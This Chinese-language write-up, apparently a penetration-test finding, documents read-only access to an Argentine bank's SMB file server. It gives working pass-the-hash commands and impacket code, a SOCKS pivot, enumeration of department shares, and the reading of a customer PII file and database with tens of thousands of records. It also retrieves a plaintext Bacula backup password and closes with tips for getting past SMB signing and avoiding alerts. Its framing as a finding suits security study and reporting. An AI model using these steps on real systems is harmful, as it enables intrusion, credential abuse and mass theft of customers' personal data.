# SMB 文件服务器部门共享全量可读（客户 PII + 生产接口交换区 + Bacula FD 口令）

> 类别：info-leak / data-exposure　严重度：high
> 入口：SMB 445（<HOST>，共享 D$、C$）　前提：一个具备该主机管理权限账号的 NT 哈希（PtH）

## 0. 前置

- 已获取 <DOMAIN>\<admin_user>（域管或本地管理员 RID500）的 NT 哈希，来源可为 DCSync / SAM / LSA secrets。
- 到 <HOST>:445 可达。内网不可直达时：SOCKS（如 suo5）→ 本地 tcp forwarder 把 <HOST>:445 映射到 127.0.0.<n>:445。
- 纪律：全程只读（listPath / getFile），不写、不改、不删。

## 1. 建会话并确认共享

```bash
smbclient.py -hashes :<REDACTED_NT_HASH> -no-pass \
  '<DOMAIN>/<admin_user>@<HOST>' -target-ip 127.0.0.<n>
```

交互内：

```
> shares
ADMIN$   C$   D$   <CUSTOM_SHARE>   IPC$
> use D$
> ls
```

判据：`D$` 与 `C$` 均在列，且当前身份可直接 `use`。

## 2. 部门共享树枚举（impacket，只读）

```python
from impacket.smbconnection import SMBConnection

HOST, FWD, DOMAIN, USER = '<HOST>', '127.0.0.<n>', '<DOMAIN>', '<admin_user>'
NT = '<REDACTED_NT_HASH>'

conn = SMBConnection(HOST, FWD, sess_port=445)
conn.login(f'{DOMAIN}\\{USER}', '', nthash=NT)      # PtH

for f in conn.listPath('D$', r'<SHARE_ROOT>\*'):
    if f.is_directory() and f.get_longname() not in ('.', '..'):
        print(f.get_longname(), f.get_mtime_epoch())
```

观测到的形态（36 个部门目录，无按需授权隔离）：

```
Administracion          Archivo                 Auditoria BCRA
Back Office             BancaEmpresa            BancaPersonal
CALL                    CobranzaLegales         Comercial
Contratos y Contrataciones  Directorio          Evidencias de Gestión PLAFTFP
GIR                     Gobierno Societario     InspeccionBCRA2026
Interfaces              Jurídico                Lavado
Legajos Digitales       Legales                 Microstrategy
Operaciones             OyP                     Pago a Proveedores
PAI                     Riesgo                  Servicios Internos
SolicitudCertificado    Tarjetas                Telemarketing
Tesoreria               TI
```

判据：单次 listPath 返回数十个部门目录 → 管理员对全部门共享扁平可见。

## 3. 客户 PII 主档：先量级后内容

```
getFile('D$', r'<SHARE_ROOT>\BancaPersonal\bitacora nueva\BASE CLIENTES.csv')
```

- 体积 1,887,544 B，共 16,211 行（表头 1 行 + 16,210 条记录）。
- 表头（西语区常用 `;` 分隔 + UTF-8 BOM）：

```
CUIL;NOMBRE;EDAD;LUGAR DE TRABAJO;RANGO DE INGRESOS;FIJO;CELULAR;MAIL
```

- 抽样记录（示例已脱敏）：

```
<CUIL>;<APELLIDO NOMBRE>;72 Años;<OCUPACION>;4.681.637 a 10.000.000;0;0;<REDACTED_EMAIL>
```

统计口径（awk，注意 BOM 与分号）：

```bash
f='BASE CLIENTES.csv'
wc -l "$f"
cut -d';' -f1 "$f" | sort -u | wc -l      # 唯一 CUIL
awk -F';' 'NR>1 && $8!="" && $8!="0"' "$f" | wc -l   # 含邮箱
awk -F';' 'NR>1 && $7!="" && $7!="0"' "$f" | wc -l   # 含手机
```

同目录 SQLite 主库：

```bash
sqlite3 clientes.db '.tables' 'select count(*) from clientes;' 'pragma table_info(clientes);'
sqlite3 clientes.db 'select count(*) from asignaciones_venta;'
```

观测：`clientes` 17,035 行，列 (cuil, nombre, edad, lugar_trabajo, rango_ingresos, telefono_fijo, celular, mail)；
`asignaciones_venta` 2,209 行（oficial / fecha_asignacion / asignado_por / campana_id）。

判据：字段覆盖「身份 + 联系方式 + 单位 + 收入区间」，行数万级 → 客户 PII 可批量外带。

## 4. 生产接口交换区（SIDEBA ↔ 渠道）

```
listPath('D$', r'<SHARE_ROOT>\Interfaces\*')
```

观测：72 个接口目录，含

```
InterfazECHEQ_CONCILIACION_desdeSideba      (mtime 2026-11-06 03:08)
InterfazBloqueoTarjeta_desdeFD
InterfazTarifariosRegTransp
InterfazCargosyCom_desdeSIDEBA
InterfazResumenesAC_desdeSideba             (mtime 2026-11-02 20:33)
```

判据：目录数数十 + mtime 为近几日 → 在线生产接口报文面暴露，可按需取报文样本验证字段。

## 5. 卡组织/错误文件、停卡文件

```
listPath('D$', r'<SHARE_ROOT>\Tarjetas\*')
```

观测：`RM2307251.DAT (1).ERRORES` 19,977,100 B（2025-12-03）；`BloqueoTarjeta\BO225D_*`（停用/冻结文件）。

## 6. C$ 侧基础设施凭据（Bacula FileDaemon）

```
getFile('C$', r'bacula\<host>-fd.conf')
```

```
Name = <host>-fd
Address = <host>.<domain>
FDPort = 9102
Password = "<REDACTED_BACULA_FD_PASSWORD>"
```

判据：明文 FileDaemon 口令 → 可伪造 backup client 与 director 建立会话（Bacula 默认不加密）。

## 7. 证伪条件

- 同一哈希 login 失败 / 列不出 D$ → 本条不成立（先换账号或检查 445 可达性）。
- 主档 CSV 的列名与行数量级不符，或 clientes.db 无 clientes 表 → 该目录不构成 PII 主档。
- Interfaces 目录为空或全为历史归档（mtime 数月前）→ 生产接口面结论需降级。

## 8. 常见失败原因

| 现象 | 原因 | 处置 |
|---|---|---|
| D$/C$ 全部 ACCESS_DENIED | 用的是普通域账号 | 换域管/本地管理员 NT 哈希 |
| login OK 但 listPath 报错 | 端口转发时 -target-ip 与实际连接目标不一致 | 连 127.0.0.<n>，host 参数传真实主机名 |
| NTLM 认证被拒 | 目标强制 SMB signing / Kerberos-only | 改用票据 (-k) 或从已控主机发起 |
| CSV 只解析出 1 列 | UTC-8 BOM + `;` 分隔 | 用 `-F';'`、去掉 BOM |
| 拉整树超时/告警 | 全量递归下载 | 只列目录+体积+时间，按需取样本 |